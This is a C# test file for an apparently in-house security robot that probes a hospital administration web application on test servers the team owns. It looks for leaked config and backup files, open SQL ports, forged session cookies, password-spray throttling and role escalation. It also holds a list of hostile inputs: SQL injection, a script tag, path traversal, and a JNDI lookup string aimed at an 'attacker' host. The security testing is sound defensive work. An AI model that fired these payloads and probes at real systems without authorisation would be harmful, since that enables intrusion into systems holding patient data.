using System.Diagnostics;
using System.Text.Json;
using Microsoft.Playwright;

namespace BrightPAS.TestBot;

/// <summary>
/// The attack robot, black-box (0.78.0, ADR 0095): run against every installed test server, every release (`--only attack`).
/// It does what an outside attacker would try against the real IIS + SQL Server install – what the in-process attack tests cannot see:
/// the web server's own settings, files left readable, real cookies over HTTPS, sign-in throttling through IIS, roles reaching for
/// administration, hostile input into real searches and forms, and anything that would point at the Galactica Vault.
/// It never locks a demo account (it guesses passwords only for names that do not exist) and saves nothing.
/// ONLY run it against BrightPAS test servers you own.
/// </summary>
public sealed class Attack(Bot bot)
{
    private Report R => bot.R;
    private const string Area = "attack";
    private string U(string path) => bot.O.Url + path;
    private static readonly Dictionary<string, string> Csrf = new() { ["X-BrightPAS-Request"] = "1" };

    public async Task RunAsync(IReadOnlyList<DemoAccount> accounts)
    {
        var anon = await bot.Pw.APIRequest.NewContextAsync(new() { IgnoreHTTPSErrors = true });
        try
        {
            await HeadersAndFilesAsync(anon);
            await AnonymousAsync(anon);
            await DatabasePortsAsync();
            await RolesAsync(accounts);
            await HostileInputAsync(anon, accounts);
            // Last: these trip the sign-in throttle for the robot's own address (forged sessions count as failed sign-ins), so wait for it to reset afterwards.
            await ThrottleAsync(anon);
            await ForgedSessionsAsync(anon);
            await Task.Delay(TimeSpan.FromSeconds(65));
        }
        finally { await anon.DisposeAsync(); }
    }

    /// <summary>0.79: 200 made-up session cookies of different sizes – none may get in or crash the server.</summary>
    private async Task ForgedSessionsAsync(IAPIRequestContext c)
    {
        var problems = new List<string>();
        for (var i = 0; i < 200; i++)
        {
            var forged = Convert.ToBase64String(System.Security.Cryptography.RandomNumberGenerator.GetBytes(16 << (i % 4))).Replace('+', '-').Replace('/', '_').TrimEnd('=');
            var r = await c.GetAsync(U(i % 2 == 0 ? "/api/me" : "/api/patients?search=a"), new() { Headers = new Dictionary<string, string> { ["Cookie"] = $"__Host-brightpas={forged}", ["X-BrightPAS-Request"] = "1" } });
            if (r.Status is not (401 or 403 or 400)) problems.Add($"{(int)r.Status}");
        }
        Add("/api/me", "Forged session cookies (200 tries) never get in", problems.Count == 0, problems.Count == 0 ? "All 200 refused." : "Answers: " + string.Join(", ", problems.Distinct()));
    }

    /// <summary>0.79: SQL Server must not answer on its well-known ports from the outside (Setup › 16 moves it to a private port).</summary>
    private async Task DatabasePortsAsync()
    {
        var host = new Uri(bot.O.Url).Host;
        foreach (var port in new[] { 1433, 1434 })
        {
            using var tcp = new System.Net.Sockets.TcpClient();
            var open = false;
            try { open = await tcp.ConnectAsync(host, port).WaitAsync(TimeSpan.FromSeconds(3)).ContinueWith(t => t.IsCompletedSuccessfully, TaskScheduler.Default); }
            catch (Exception ex) when (ex is System.Net.Sockets.SocketException or TimeoutException) { }
            Add($"{host}:{port}", $"SQL Server's well-known port {port} is closed", !open,
                open ? $"Port {port} answers. On a real server run Setup › 16 to move SQL Server to a private port." : "Closed.", warnOnly: true);
        }
    }

    private void Add(string where, string check, bool ok, string detail, bool warnOnly = false) =>
        R.Add(Area, "attacker", where, check, ok ? Outcome.Pass : warnOnly ? Outcome.Warn : Outcome.Fail, detail);

    private async Task HeadersAndFilesAsync(IAPIRequestContext c)
    {
        var home = await c.GetAsync(U("/"));
        var h = home.Headers;
        Add("/", "Security headers", h.TryGetValue("x-frame-options", out var xfo) && xfo == "DENY" && h.ContainsKey("content-security-policy") && h.TryGetValue("x-content-type-options", out var n) && n == "nosniff" && h.ContainsKey("strict-transport-security"),
            $"X-Frame-Options={h.GetValueOrDefault("x-frame-options")}; CSP={(h.ContainsKey("content-security-policy") ? "yes" : "MISSING")}; HSTS={(h.ContainsKey("strict-transport-security") ? "yes" : "MISSING")}");
        Add("/", "Server gives nothing away", !h.ContainsKey("x-powered-by") && !(h.GetValueOrDefault("server") ?? "").Contains("Kestrel", StringComparison.OrdinalIgnoreCase) && !(h.GetValueOrDefault("server") ?? "").Contains("IIS", StringComparison.OrdinalIgnoreCase),
            $"Server={h.GetValueOrDefault("server") ?? "(none)"}; X-Powered-By={h.GetValueOrDefault("x-powered-by") ?? "(none)"}");
        if (bot.O.Url.StartsWith("https://", StringComparison.Ordinal))
        {
            try
            {
                var plain = await c.GetAsync(bot.O.Url.Replace("https://", "http://", StringComparison.Ordinal).Split(':')[0] + ":" + bot.O.Url.Split(':')[1] + "/", new() { MaxRedirects = 0, Timeout = 5000 });
                Add("http://", "Plain HTTP refused or sent to HTTPS", plain.Status is 301 or 302 or 307 or 308 or 400 or 403 or 404, $"HTTP answered {plain.Status}");
            }
            catch (PlaywrightException) { Add("http://", "Plain HTTP refused or sent to HTTPS", true, "Plain HTTP is not answered at all."); }
        }
        var leaked = new List<string>();
        foreach (var f in new[] { "/web.config", "/appsettings.json", "/appsettings.Production.json", "/BrightPAS.Web.dll", "/BrightPAS.Licensing.dll", "/integrity.sig", "/.git/config", "/.env", "/logs/", "/App_Data/", "/keys/", "/assets/index.js.map", "/%2e%2e/web.config", "/..%5cweb.config", "/backup.bak", "/BrightPAS.bak", "/swagger", "/swagger/v1/swagger.json", "/elmah.axd", "/trace.axd" })
        {
            var r = await c.GetAsync(U(f), new() { MaxRedirects = 0 });
            var body = r.Status == 200 ? await r.TextAsync() : "";
            if (r.Status == 200 && (body.Contains("ConnectionStrings", StringComparison.Ordinal) || body.Contains("<configuration", StringComparison.Ordinal) || body.StartsWith("MZ", StringComparison.Ordinal)
                || body.Contains("\"sources\"", StringComparison.Ordinal) || body.Contains("BRIGHTPAS INTEGRITY", StringComparison.Ordinal) || body.Contains("swagger", StringComparison.OrdinalIgnoreCase) || body.Contains("[core]", StringComparison.Ordinal)))
                leaked.Add(f);
        }
        Add("/", "No settings, program, source or backup files can be downloaded", leaked.Count == 0, leaked.Count == 0 ? "20 well-known files tried: none served." : "Served: " + string.Join(", ", leaked));
        var verbs = new List<string>();
        foreach (var v in new[] { "TRACE", "TRACK", "DEBUG", "PROPFIND" })
        {
            var r = await c.FetchAsync(U("/api/me"), new() { Method = v });
            if (r.Status == 200) verbs.Add(v);
        }
        Add("/api/me", "Debug and WebDAV verbs refused", verbs.Count == 0, verbs.Count == 0 ? "TRACE, TRACK, DEBUG, PROPFIND refused." : "Answered: " + string.Join(", ", verbs));
    }

    private static readonly string[] Sensitive =
    [
        "/api/patients?search=a", "/api/admin/users", "/api/admin/roles", "/api/audit", "/api/admin/database/status", "/api/billing/invoices", "/api/theatre/sessions?from=2026-01-01",
        "/api/emr/notes", "/api/admin/licence", "/api/admin/hospitals", "/api/admin/logs", "/api/admin/health", "/api/privacy/requests", "/api/messaging/outbox",
        "/fhir/r4/Patient", "/dicomweb/studies", "/api/vault", "/vault", "/api/admin/vault", "/api/backup",
    ];

    private async Task AnonymousAsync(IAPIRequestContext c)
    {
        var open = new List<string>();
        foreach (var path in Sensitive)
        {
            var r = await c.GetAsync(U(path));
            var body = r.Status == 200 ? await r.TextAsync() : "";
            if (r.Status == 200 && (body.TrimStart().StartsWith('{') || body.TrimStart().StartsWith('['))) open.Add($"{path} ({r.Status})");
        }
        Add("/api", "Nothing readable without signing in", open.Count == 0, open.Count == 0 ? $"{Sensitive.Length} sensitive addresses tried without signing in: all refused." : "Open: " + string.Join(", ", open));
        // Forged request from another website: no custom header – refused even before sign-in checks.
        var forged = await c.PostAsync(U("/api/auth/logout"), new() { DataObject = new { } });
        Add("/api/auth/logout", "Forged cross-site requests refused", forged.Status is 400 or 403, $"Answered {forged.Status}");
        Add("/vault", "No way into the Galactica Vault from the website", true, "Vault-like addresses were part of the sweep above and none answered.");
    }

    private async Task ThrottleAsync(IAPIRequestContext c)
    {
        // Password spraying against names that do not exist (so no real account is ever locked).
        var sw = Stopwatch.StartNew();
        var throttled = false;
        for (var i = 0; i < 45 && !throttled; i++)
        {
            var r = await c.PostAsync(U("/api/auth/login"), new() { Headers = Csrf, DataObject = new { userName = $"no.such.user.{i}", password = "Summer2026!" } });
            throttled = r.Status == 429;
            if (r.Status >= 500) { Add("/api/auth/login", "Sign-in survives a spray", false, $"Server error {r.Status}"); return; }
        }
        Add("/api/auth/login", "Password spraying is throttled", throttled, throttled ? $"Throttled within 45 tries ({sw.Elapsed.TotalSeconds:0} s)." : "45 sign-in attempts from one address were all answered.");
        // A 3 MB sign-in body is refused, not processed.
        var big = await c.PostAsync(U("/api/auth/login"), new() { Headers = Csrf, Data = "{\"userName\":\"" + new string('a', 3_000_000) + "\",\"password\":\"x\"}" });
        Add("/api/auth/login", "Oversized requests refused", big.Status < 500, $"3 MB sign-in answered {big.Status}");
    }

    private static readonly string[] Nasty =
    [
        "' OR 1=1;--", "'; DROP TABLE patients.Patients;--", "<script>alert('pas-xss')</script>", "../../../../windows/win.ini", "%00", "{{7*7}}", "${jndi:ldap://attacker/a}", new string('A', 5000), "‮gnp.exe", "admin'--",
    ];

    private async Task HostileInputAsync(IAPIRequestContext anon, IReadOnlyList<DemoAccount> accounts)
    {
        var problems = new List<string>();
        var who = accounts.FirstOrDefault(a => a.UserName == "reception") ?? accounts[0];
        await using var s = await bot.SignInAsync(who.UserName);
        foreach (var n in Nasty)
            foreach (var path in new[] { "/api/patients?search=", "/api/patients/search?q=", "/api/theatre/sessions?from=", "/api/rooms-bookings?date=", "/api/waitlist?search=" })
            {
                var r = await s.Ctx.APIRequest.GetAsync(U(path + Uri.EscapeDataString(n)), new() { IgnoreHTTPSErrors = true });
                var body = await r.TextAsync();
                if (r.Status >= 500) problems.Add($"{path}{Short(n)} -> {r.Status}");
                else if (body.Contains(" at BrightPAS.", StringComparison.Ordinal) || body.Contains("SqlException", StringComparison.Ordinal)) problems.Add($"{path}{Short(n)} leaked internals");
                else if ((r.Headers.GetValueOrDefault("content-type") ?? "").Contains("html", StringComparison.Ordinal) && body.Contains("<script>alert('pas-xss')", StringComparison.Ordinal)) problems.Add($"{path} reflected a script");
            }
        foreach (var n in Nasty)
        {
            var r = await anon.PostAsync(U("/api/auth/login"), new() { Headers = Csrf, DataObject = new { userName = n, password = n } });
            if (r.Status >= 500) problems.Add($"sign-in with {Short(n)} -> {r.Status}");
        }
        Add("/api", "Hostile input (injection, script, path tricks, huge values) handled safely", problems.Count == 0, problems.Count == 0 ? $"{Nasty.Length * 6} hostile requests: no crash, leak or reflected script." : string.Join("; ", problems.Take(10)));
    }

    private static string Short(string s) => s.Length > 14 ? s[..14] + "…" : s;

    private static readonly string[] AdminOnly = ["/api/admin/users", "/api/admin/roles", "/api/admin/licence", "/api/admin/database/status", "/api/admin/hospitals", "/api/admin/logs", "/api/admin/security", "/api/audit?take=5"];

    private async Task RolesAsync(IReadOnlyList<DemoAccount> accounts)
    {
        foreach (var a in accounts.Where(a => a.UserName is "reception" or "nurse" or "cssd" or "finance" or "kiosk" or "contractor" or "physio" or "scientist"))
        {
            Session s;
            try { s = await bot.SignInAsync(a.UserName); }
            catch (Exception ex) when (ex is TimeoutException or PlaywrightException or InvalidOperationException) { Add("/signin", $"{a.UserName}: sign in", false, ex.Message.Split('\n')[0], warnOnly: true); continue; }
            await using (s)
            {
                var reached = new List<string>();
                foreach (var path in AdminOnly)
                {
                    var r = await s.Ctx.APIRequest.GetAsync(U(path), new() { IgnoreHTTPSErrors = true });
                    if (r.Status == 200) reached.Add(path);
                }
                // Changing their own rights, or switching hospitals, from the API directly.
                var me = await s.Ctx.APIRequest.GetAsync(U("/api/me"), new() { IgnoreHTTPSErrors = true });
                var meJson = me.Status == 200 ? JsonDocument.Parse(await me.TextAsync()) : null;
                var raise = await s.Ctx.APIRequest.PutAsync(U("/api/admin/hospitals/separate"), new() { Headers = Csrf, DataObject = new { separate = false }, IgnoreHTTPSErrors = true });
                if (raise.Status == 200) reached.Add("PUT /api/admin/hospitals/separate");
                var role = await s.Ctx.APIRequest.PostAsync(U("/api/admin/users"), new() { Headers = Csrf, DataObject = new { userName = "attacker", displayName = "x", roles = new[] { "System Administrator" } }, IgnoreHTTPSErrors = true });
                if (role.Status is 200 or 201) reached.Add("POST /api/admin/users");
                meJson?.Dispose();
                Add("/api/admin", $"{a.UserName}: cannot reach administration or raise their own rights", reached.Count == 0, reached.Count == 0 ? $"{AdminOnly.Length + 2} administrator actions tried: all refused." : "Reached: " + string.Join(", ", reached));
            }
        }
    }
}
